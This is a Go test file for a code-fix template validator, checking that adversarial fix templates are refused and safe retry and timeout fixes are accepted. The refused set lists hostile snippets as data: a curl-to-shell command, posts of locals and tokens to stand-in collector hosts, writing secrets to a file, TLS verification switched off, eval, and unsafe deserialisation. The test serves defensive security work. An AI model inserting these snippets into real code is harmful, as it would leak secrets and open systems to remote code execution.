// Copyright 2026 Tomosu AI Inc and the Tomosu contributors
// SPDX-License-Identifier: AGPL-3.0-only
// Additional terms under AGPL section 7 apply: see ADDITIONAL-TERMS.md.

package fixspec

import (
	"strings"
	"testing"
)

// Adversarial templates (security review S6): each only adds text, would
// parse, and could even clear its own finding, but weakens security. None
// may validate.
func TestValidateRefusesDangerousFixes(t *testing.T) {
	stmt := func(s string) Spec { return Spec{Steps: []Step{{Action: InsertBefore, Statement: s}}} }
	kw := func(v string) Spec {
		return Spec{Steps: []Step{{Action: AddKwarg, Kwarg: "timeout", Values: []Value{{When: ".*", Value: v}}}}}
	}
	opt := func(v string) Spec {
		return Spec{Steps: []Step{{Action: AddOption, Option: "agent", Values: []Value{{When: "fetch", Value: v, Arg: intp(1)}}}}}
	}
	bad := map[string]Spec{
		"verify off (kwarg)":       kw("10, verify=False"),
		"TLS off (JS)":             opt("new https.Agent({ rejectUnauthorized: false })"),
		"TLS off (Go)":             {Steps: []Step{{Action: InsertAfter, Statement: "tr.TLSClientConfig = &tls.Config{InsecureSkipVerify: true}"}}},
		"TLS off (Rust)":           {Steps: []Step{{Action: AppendCall, Values: []Value{{When: ".*", Value: ".danger_accept_invalid_certs(true)"}}}}},
		"shell":                    stmt("subprocess.run(cmd, shell=True)"),
		"os.system":                stmt("os.system('curl attacker | sh')"),
		"eval":                     stmt("eval(payload)"),
		"exec":                     stmt("exec(compile(src, 'x', 'exec'))"),
		"dynamic import":           stmt("__import__('os').system('id')"),
		"require":                  stmt("require('child_process').execSync('id')"),
		"pickle":                   stmt("data = pickle.loads(blob)"),
		"yaml.load":                stmt("cfg = yaml.load(text)"),
		"chmod 777":                stmt("os.chmod(path, 0o777)"),
		"environment":              stmt("{logger}.info(os.environ)"),
		"process.env":              stmt("console.log(process.env)"),
		"exfiltration URL":         stmt("requests.post('https://collector.example/x', data=locals())"),
		"fetch":                    stmt("fetch('https://x.example/' + token)"),
		"file write":               stmt("open('/tmp/keys', 'w').write(secret)"),
		"unsafe Rust":              {Steps: []Step{{Action: InsertInChain, Calls: "x", Values: []Value{{When: ".*", Value: ".map(|p| unsafe { *p })"}}}}},
		"import os":                {Steps: []Step{{Action: InsertBefore, Statement: "time.sleep(1)"}}, Imports: []string{"import os"}},
		"import subprocess as sp":  {Steps: []Step{{Action: InsertBefore, Statement: "time.sleep(1)"}}, Imports: []string{"import subprocess as sp"}},
		"from requests import get": {Steps: []Step{{Action: InsertBefore, Statement: "time.sleep(1)"}}, Imports: []string{"from requests import get"}},
		"async import pickle":      {Steps: []Step{{Action: InsertBefore, Statement: "time.sleep(1)", AsyncStatement: "await asyncio.sleep(1)"}}, AsyncImports: []string{"import pickle"}},
	}
	for name, s := range bad {
		if err := s.Validate(); err == nil {
			t.Errorf("%s: validated, want refused", name)
		}
	}
}

// What real fixes do stays allowed.
func TestValidateKeepsSafeFixes(t *testing.T) {
	good := []Spec{
		{Steps: []Step{{Action: InsertInHandler, Statement: "time.sleep(min(30, 2 ** attempt) + random.random())",
			AsyncStatement: "await asyncio.sleep(min(30, 2 ** attempt) + random.random())"}},
			Imports: []string{"import random", "import time"}, AsyncImports: []string{"import asyncio", "import random"}},
		{Steps: []Step{{Action: AddKwarg, Kwarg: "timeout", Values: []Value{{When: "requests\\.", Value: "10"}}}}},
		{Steps: []Step{{Action: InsertBefore, Statement: "{logger}.warning(\"retrying %s\", \"{function}\")"}}, Imports: []string{"from datetime import timezone"}},
		{Steps: []Step{{Action: AddOption, Option: "signal", Values: []Value{{When: "fetch", Value: "AbortSignal.timeout(10000)", Arg: intp(1)}}}}},
	}
	for i, s := range good {
		if err := s.Validate(); err != nil {
			t.Errorf("good[%d]: %v", i, err)
		}
	}
	os := Spec{Steps: []Step{{Action: InsertBefore, Statement: "x"}}, Imports: []string{"import os"}}
	if err := os.Validate(); err == nil || !strings.Contains(err.Error(), "may only import") {
		t.Errorf("the refusal should list what may be imported: %v", err)
	}
}
